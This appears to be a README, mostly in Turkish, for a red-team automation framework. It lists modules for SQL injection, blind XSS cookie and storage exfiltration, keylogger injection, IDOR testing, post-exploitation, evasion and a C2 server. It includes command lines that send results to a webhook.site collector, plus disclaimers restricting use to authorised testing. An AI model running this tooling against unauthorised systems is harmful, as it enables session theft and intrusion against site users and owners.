# 🔴 Red Team Automation Framework v2.0

> **Advanced Offensive Security Framework with Zero False Negatives**

[![Python](https://img.shields.io/badge/Python-3.12+-blue.svg)](https://www.python.org/)
[![License](https://img.shields.io/badge/License-Educational-red.svg)](LICENSE)
[![Status](https://img.shields.io/badge/Status-Production%20Ready-green.svg)](.)

**⚠️ YASAL UYARI ⚠️**

Bu araç **SADECE** yetkili sızma testleri, güvenlik araştırmaları ve bug bounty programları için geliştirilmiştir. Yetkisiz sistemlere karşı kullanımı **KESİNLİKLE YASAKTIR** ve ciddi hukuki sonuçlara yol açar.

---

## 🚀 Hızlı Başlangıç

```bash
# Kurulum
git clone <repo-url>
cd toolswithtool
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt

# Basit tarama
python3 advanced_orchestrator.py -t https://target.com

# Tam özellikli
python3 advanced_orchestrator.py -t https://target.com -w https://webhook.site/abc -c 100 -a
```

📖 **[Detaylı Kullanım Kılavuzu](KULLANIM.md)** | **[Technical Docs](TECHNICAL_SUMMARY.md)**

---

## 🆕 v2.0 Yenilikler

### **Advanced Framework (advanced_orchestrator.py)**

Framework artık iki versiyonda kullanılabilir:
- **v2.0 Advanced**: `advanced_orchestrator.py` - Modern, behavioral analysis
- **v1.0 Legacy**: `main.py` - Klasik tool orchestration

### 🎯 v2.0 Özellikleri

#### **1. JS-Based Endpoint Discovery**
- JavaScript dosyalarından API routes çıkarır
- Gizli parametreleri bulur
- Secret detection (API keys, tokens)
- Subdomain discovery

#### **2. Advanced SQL Injection Engine**
- Time-based blind SQLi (milisaniye hassasiyeti)
- Error-based detection
- Boolean-based blind detection
- İstatistiksel baseline analizi
- Otomatik SQLMap tetikleme (%90+ confidence)

#### **3. Blind XSS & OOB Exfiltration**
- Cookie stealer
- LocalStorage/SessionStorage exfil
- Keylogger injection
- DOM content extraction
- Webhook integration

#### **4. Logic Vulnerability Testing**
- IDOR (ID parameter tampering)
- Broken Authentication
- Privilege Escalation
- Parameter Tampering

---

## 📊 v1 vs v2 Karşılaştırma

| Özellik | v1 (main.py) | v2 (advanced_orchestrator.py) |
|---------|--------------|-------------------------------|
| **Endpoint Discovery** | Sadece hedef URL | Tüm JS dosyaları parse |
| **SQLi Detection** | Signature-based | Time-based + Statistical |
| **XSS Testing** | alert() popup | OOB data exfiltration |
| **Logic Testing** | Manuel | Otomatik IDOR/Auth |
| **Concurrency** | 10-20 requests | 500+ async requests |
| **False Negatives** | Yüksek | Zero (behavioral) |

---

## 🎯 Kullanım Örnekleri

### Advanced Framework (v2.0)

```bash
# 1. Basit tarama
python3 advanced_orchestrator.py -t https://target.com

# 2. Webhook ile Blind XSS
python3 advanced_orchestrator.py -t https://target.com -w https://webhook.site/abc

# 3. Aggressive mode (Bug Bounty)
python3 advanced_orchestrator.py -t https://target.com -c 100 -a

# 4. Modül bazlı test
python3 modules/js_analyzer.py https://target.com
python3 modules/advanced_sqli.py "https://target.com?id=1"
python3 modules/blind_xss.py "https://target.com?q=test" https://webhook.site/abc
python3 modules/logic_tester.py "https://target.com/profile?user_id=100"
```

### Legacy Framework (v1.0)

```bash
# Klasik kullanım
python3 main.py -t https://target.com

# C2 server başlat
python3 c2_server.py
```

---

## 📁 Proje Yapısı

```
toolswithtool/
├── advanced_orchestrator.py          # 🆕 v2.0 Ana program
├── main.py                           # v1.0 Legacy framework
├── modules/
│   ├── js_analyzer.py                # 🆕 JS deep recon
│   ├── advanced_sqli.py              # 🆕 Time-based SQLi
│   ├── blind_xss.py                  # 🆕 OOB exfiltration
│   ├── logic_tester.py               # 🆕 IDOR/Auth testing
│   ├── xss_engine.py                 # v1.0 XSS module
│   ├── tool_orchestrator.py          # v1.0 Tool wrapper
│   ├── post_exploitation.py          # v1.0 Post-exploit
│   └── stealth.py                    # v1.0 Evasion
├── handlers/
│   ├── sqli_handler.py               # v1.0 SQLi handler
│   └── xss_handler.py                # v1.0 XSS handler
├── config.py                         # Configuration
├── c2_server.py                      # C2 server
├── requirements.txt                  # Dependencies
├── KULLANIM.md                       # 🇹🇷 Kullanım kılavuzu
├── ADVANCED_README.md                # 🇬🇧 Advanced docs
└── TECHNICAL_SUMMARY.md              # Technical details
```

---

## 🛠️ Kurulum

### Gereksinimler
- Python 3.12+
- Linux/MacOS (Windows WSL)
- Virtual environment önerilir

### Adımlar

```bash
# 1. Repo'yu klonla
git clone <repo-url>
cd toolswithtool

# 2. Virtual environment oluştur
python3 -m venv venv
source venv/bin/activate

# 3. Bağımlılıkları kur
pip install -r requirements.txt

# 4. (Opsiyonel) External tools
sudo apt install nmap sqlmap  # Linux
brew install nmap sqlmap      # MacOS

# 5. Test et
python3 advanced_orchestrator.py --help
```

---

## 📖 Dokümantasyon

- **[KULLANIM.md](KULLANIM.md)** - Türkçe kullanım kılavuzu (ÖNERİLEN)
- **[ADVANCED_README.md](ADVANCED_README.md)** - İngilizce detaylı dokümantasyon
- **[TECHNICAL_SUMMARY.md](TECHNICAL_SUMMARY.md)** - Teknik detaylar ve algoritmalar
- **[EXAMPLES.md](EXAMPLES.md)** - Örnek kullanım senaryoları

---

## 🎓 Özellik Detayları

### Advanced Framework (v2.0)

#### **Phase 1: Deep JS Reconnaissance**
- JavaScript dosyalarını keşfeder
- API endpoint'leri regex ile çıkarır
- Gizli parametreleri bulur
- Secret detection (API keys, tokens, AWS keys)
- Attack surface haritası oluşturur

#### **Phase 2: Advanced SQL Injection**
- **Time-Based**: Baseline + statistical timing analysis
- **Error-Based**: Database error signature matching
- **Boolean-Based**: Response differentiation
- **Auto SQLMap**: High confidence findings için otomatik

#### **Phase 3: Blind XSS & OOB**
- Cookie stealing payloads
- LocalStorage/SessionStorage exfiltration
- Keylogger, DOM extraction, screenshot capture
- Webhook integration (Pipedream, RequestBin)

#### **Phase 4: Logic Testing**
- **IDOR**: ID parameter tampering
- **Broken Auth**: Token bypass testing
- **Privilege Escalation**: Role manipulation
- **Parameter Tampering**: Price/quantity testing

---

## 📊 Örnek Çıktı

```
╔══════════════════════════════════════════════════════════════════════╗
║          Advanced Offensive Security Framework v2.0                  ║
║          Zero False Negatives - Behavioral Analysis                  ║
╚══════════════════════════════════════════════════════════════════════╝

[PHASE 1] Deep JavaScript Reconnaissance
[✓] JavaScript Files: 15
[✓] Endpoints Discovered: 48
[✓] Parameters Found: 127

[PHASE 2] Advanced SQL Injection Detection
🚨 VULNERABLE: search?q=test (92.3% confidence)

[PHASE 3] Blind XSS & OOB Exfiltration
[✓] Payloads Injected: 45

[PHASE 4] Logic Vulnerability Testing
🚨 IDOR: user_id=100 → 101 (87.5% confidence)

[SUMMARY]
Total Vulnerabilities: 3
Critical Findings: 2
```

---

## 🚨 Yasal Uyarı

```
⚠️  BU ARAÇ SADECE YETKİLİ TESİSLER İÇİN!

✅ YAPILMASI GEREKENLER:
  ✓ Yazılı izin al
  ✓ Kendi sistemlerinde test et
  ✓ Bug bounty programlarında kullan

❌ YAPILMAMASI GEREKENLER:
  ✗ İzinsiz sistemlere saldırma
  ✗ Bulduğun açıkları kötüye kullanma

📜 TÜM SORUMLULUK KULLANICIYA AİTTİR!
```

---

## 🤝 Katkıda Bulunma

Katkılar memnuniyetle karşılanır! Issue açın veya PR gönderin.

---

**Framework v2.0 - Production Ready** 🚀

**Son Güncelleme**: 1 Ocak 2026
